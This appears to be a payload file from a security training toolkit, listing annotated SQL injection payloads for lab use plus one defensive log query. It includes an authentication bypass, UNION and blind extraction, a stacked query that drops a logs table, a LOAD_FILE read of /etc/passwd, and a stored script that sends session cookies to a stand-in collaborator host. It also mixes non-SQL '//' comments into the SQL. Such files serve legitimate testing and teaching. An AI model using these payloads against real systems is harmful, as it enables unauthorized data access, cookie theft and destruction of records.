-- argus/polyglot/sql/sqli_payloads.sql
-- ------------------------------------------------------------
-- SQL role in cybersecurity:
--   - Database security, SQL injection, querying SIEM/logs
--
-- Educational SQL injection payloads for testing injectable
-- parameters in authorized labs.  Each payload is annotated
-- with the technique it demonstrates.
//
// Usage: place the payload after a vulnerable parameter, e.g.
//   ?id=1' OR '1'='1 -- 
-- Authorized labs only.
// ------------------------------------------------------------

-- 1. Authentication bypass (classic OR always-true)
--    ?id=1' OR '1'='1 -- 
SELECT * FROM users WHERE id = '' OR '1'='1' -- '

-- 2. UNION-based extraction (column count discovery)
--    ORDER BY to find column count, then UNION SELECT
SELECT * FROM products WHERE id = 1 UNION SELECT null,@@version,null--

-- 3. Blind boolean-based SQLi
--    IF(substring((SELECT user()),1,1)='r',1,0)
SELECT IF(SUBSTRING((SELECT USER()),1,1)='r',1,0);

-- 4. Time-based blind SQLi (MySQL)
--    ?id=1' AND SLEEP(5)-- 
SELECT * FROM items WHERE id = 1 AND SLEEP(5)-- 

-- 5. Stacked queries (multiple statements)
--    ?id=1; DROP TABLE logs; --
SELECT * FROM items WHERE id = 1; DROP TABLE logs; --

-- 6. Out-of-band / DNS exfiltration (MySQL)
--    LOAD_FILE or INTO OUTFILE / DNS via SELECT ... INTO DUMPFILE
SELECT LOAD_FILE('/etc/passwd');

-- 7. Second-order / stored payload (stored in DB, executed later)
--    Inserted into a comment field, rendered unsanitized on view
INSERT INTO comments (body) VALUES ('<script>fetch(\'https://argus-collaborator.example/?c=\'+document.cookie)</script>');

-- 8. SIEM / log query example (read-only, defensive)
--    Find failed logins by source IP in the last hour
SELECT source_ip, COUNT(*) AS failures, MAX(timestamp) AS last_attempt
FROM auth_logs
WHERE event = 'failed_login'
  AND timestamp >= NOW() - INTERVAL 1 HOUR
GROUP BY source_ip
HAVING failures > 5
ORDER BY failures DESC;
